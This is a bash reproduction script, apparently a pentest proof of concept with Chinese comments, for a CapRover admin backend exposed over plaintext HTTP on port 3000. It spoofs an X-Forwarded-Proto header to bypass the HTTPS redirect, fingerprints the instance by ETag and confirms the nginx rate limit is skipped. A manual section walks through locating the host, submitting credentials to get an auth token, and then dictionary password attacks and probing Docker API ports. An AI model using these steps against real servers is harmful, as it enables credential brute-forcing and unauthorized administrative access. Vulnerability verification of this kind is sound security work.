#!/usr/bin/env bash
# CapRover 管理后端 3000 明文 HTTP 直连暴露 —— 判据与复现脚本
# 用法: bash caprover_plaintext_3000_backend_exposed.sh <IP> <PORT> <HTTPS_PANEL_HOST>
#   例: bash caprover_plaintext_3000_backend_exposed.sh 203.0.113.10 3000 captain.example.com
set -u
IP="${1:?IP}"; PORT="${2:-3000}"; PANEL="${3:?HTTPS panel host}"
CURL="curl -s --noproxy * --max-time 12"
H='X-Forwarded-Proto: https'

echo "=== [0] 默认行为：是否有 302 强制 HTTPS ==="
$CURL -o /dev/null -w 'bare     -> %{http_code} %{redirect_url}\n' -X POST -H 'Content-Type: application/json' -d '{}' "http://${IP}:${PORT}/api/v2/login"
$CURL -o /dev/null -w 'with XFP -> %{http_code} %{redirect_url}\n' -X POST -H 'Content-Type: application/json' -H "$H" -d '{}' "http://${IP}:${PORT}/api/v2/login"
# 期望: bare 302 -> https://<IP>:443/...  /  with XFP 200

echo "=== [1] 明文后端受保护端点（ETag 指纹，带 XFP 绕过 302） ==="
A=$($CURL -i -H "$H" "http://${IP}:${PORT}/api/v2/user/")
echo "$A" | head -8
EA=$(echo "$A" | tr -d '\r' | awk -F': ' 'tolower($1)=="etag"{print $2}')

echo "=== [2] HTTPS 面板同路径对照 ==="
B=$($CURL -i "https://${PANEL}/api/v2/user/")
echo "$B" | head -8
EB=$(echo "$B" | tr -d '\r' | awk -F': ' 'tolower($1)=="etag"{print $2}')

echo "=== [判据] 明文 ETag=[$EA]  vs  HTTPS ETag=[$EB] ==="
if [ -n "$EA" ] && [ "$EA" = "$EB" ]; then
  echo "[+] 同一 CapRover 实例的裸后端暴露成立"
else
  echo "[-] ETag 不一致或缺失：非同一实例 / 该端口不是 CapRover 后端"
fi

echo "=== [3] 面板静态页（同体佐证，带 XFP） ==="
$CURL -i -H "$H" "http://${IP}:${PORT}/" | head -12

echo "=== [4] 登录端点存活（明文口令提交面，带 XFP） ==="
$CURL -X POST -H 'Content-Type: application/json' -H "$H" -d '{}' "http://${IP}:${PORT}/api/v2/login"; echo

echo "=== [5] 限速对照（各 40 发空登录，看 429） ==="
echo -n "plaintext :3000 -> "; for i in $(seq 40); do
  $CURL -o /dev/null -w '%{http_code} ' -X POST -H 'Content-Type: application/json' -H "$H" -d '{}' "http://${IP}:${PORT}/api/v2/login"; done; echo
echo -n "https  :443     -> "; for i in $(seq 40); do
  $CURL -o /dev/null -w '%{http_code} ' -X POST -H 'Content-Type: application/json' -d '{}' "https://${PANEL}/api/v2/login"; done; echo

# 判据汇总
# 0) 裸请求 302 Location: https://<IP>:443/...  = CapRover 自带 X-Forwarded-Proto 强制跳转
#    加 X-Forwarded-Proto: https 后 200      = 该保护仅看头部，明文通道直接打通
# 1) GET /api/v2/user/（带 XFP）明文侧 200 + X-Powered-By: Express + body {"status":1106,...}
# 2) 与 HTTPS 面板同路径 ETag 逐字节相同  => 同一实例（不是"同款默认页"）
# 3) GET / 返回 <title>CapRover | Server Dashboard</title>，与 HTTPS 面板同 ETag
# 4) POST /api/v2/login 空体 => {"status":1000,"description":"password is empty."}（端点活）
# 5) 3000 侧无 429 而 443 侧出现 429 => nginx 层限速被绕过，口令注入面扩大
# 边界：本暴露不提升权限；/api/v2/* 受保护端点仍返回 1106(corrupted)/1105(not authenticated)。

# ---------------------------------------------------------------------------
# 附：手把手 curl 版（不跑脚本时照着敲）
# ---------------------------------------------------------------------------
# ① 定位：从 443 面板域名反查同机 IP，再 nmap -Pn -sT -p- <IP> / naabu 扫 3000
#    典型线索：响应头 X-Powered-By: Express，错误信封 {"status":<code>,"description":...,"data":{}}
#
# ② 基线（必做）：证明默认是 302 到 HTTPS，否则后面的"绕过"无从归因
# curl -s -i --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' http://<IP>:3000/api/v2/login | head -5
#   → HTTP/1.1 302 Found ; Location: https://<IP>:443/api/v2/login
#
# ③ 绕过（核心）：同一个请求加一行头，302 变 200
# curl -s -i --noproxy '*' -X POST -H 'Content-Type: application/json' -H 'X-Forwarded-Proto: https' -d '{}' http://<IP>:3000/api/v2/login
#   → HTTP/1.1 200 OK ; X-Powered-By: Express ; {"status":1000,"description":"password is empty.","data":{}}
#
# ④ 同实例确认（ETag 逐字节比对，两发）
# curl -s -i --noproxy '*' -H 'X-Forwarded-Proto: https' http://<IP>:3000/api/v2/user/ | grep -iE '^(HTTP|Etag|X-Powered-By)|status'
# curl -s -i --noproxy '*' https://<HTTPS_PANEL_HOST>/api/v2/user/ | grep -iE '^(HTTP|Etag|Server)|status'
#   成立：两边 Etag 相同（实例中为 W/"3e-Rbu3fKNi0pO9O9Pzy8Drim3w+fw"），明文侧 body
#         {"status":1106,"description":"Auth token corrupted","data":{}}；HTTPS 侧 Server: nginx
#   不成立：明文侧 404/连接失败/仍有 302，或 ETag 不同 → 不是同一实例，或该端口是另一套服务
#
# ⑤ 面板静态页同体（加固证据）
# curl -s -i --noproxy '*' -H 'X-Forwarded-Proto: https' http://<IP>:3000/ | head -12
#   → 200 + <title>CapRover | Server Dashboard</title>，Content-Length ~978，
#     ETag W/"3d2-1a053e49360"，与 HTTPS 面板逐字节相同
#
# ⑥ 明文口令面（证明凭据可走明文出网）
# curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' -H 'X-Forwarded-Proto: https' \
#      -d '{"password":"<PWD>","otpToken":"<OTP>"}' http://<IP>:3000/api/v2/login
#   成功即回 captainToken ---------------------------------------------------
#   成功响应的 data.token 就是 x-captain-auth，后续管理操作：
#   curl -s --noproxy '*' -H "x-captain-auth: <TOKEN>" -H 'X-Forwarded-Proto: https' http://<IP>:3000/api/v2/user/
#   （仅对自有口令/自有实例验证；不要对他人流量做被动嗅探取证）
#
# ⑦ 限速对照（量化"绕过 nginx 限流"）
# for i in $(seq 40); do curl -s -o /dev/null -w '%{http_code} ' --noproxy '*' \
#   -X POST -H 'Content-Type: application/json' -H 'X-Forwarded-Proto: https' -d '{}' http://<IP>:3000/api/v2/login; done; echo
#
# 失败常见原因：
# - 3000 只在内网/被安全组挡住 → 连接超时/refused，改打 443 侧或找其它暴露端口；
# - 单靠明文访问就返回 302 且加 X-Forwarded-Proto 无效 → 该版本不是 Express 层判头，
#   而是 nginx 或云 LB 在 3000 前置做 301/302，此时应考虑直接打 :443 或找其它前置端口；
# - 明文端口其实是另一套反代（Server: nginx）→ ETag 比对会不一致，别硬下结论；
# - 有 CDN/WAF 在 3000 前置 → 出现 CF/其它 Server 头，判据失配；
# - ETag 相同但 Content-Length 不同 → 压缩/字符集差异，改用 /api/v2/user/ 全长正文 md5sum 比对；
# - 该暴露本身不提升权限（受保护端点仍 1106），后续应转向：口令凭据强度验证/字典
#   （受 nginx 限速约束消失）、面板已知漏洞、同机其它端口（Docker API 2375/2376、3001 等）。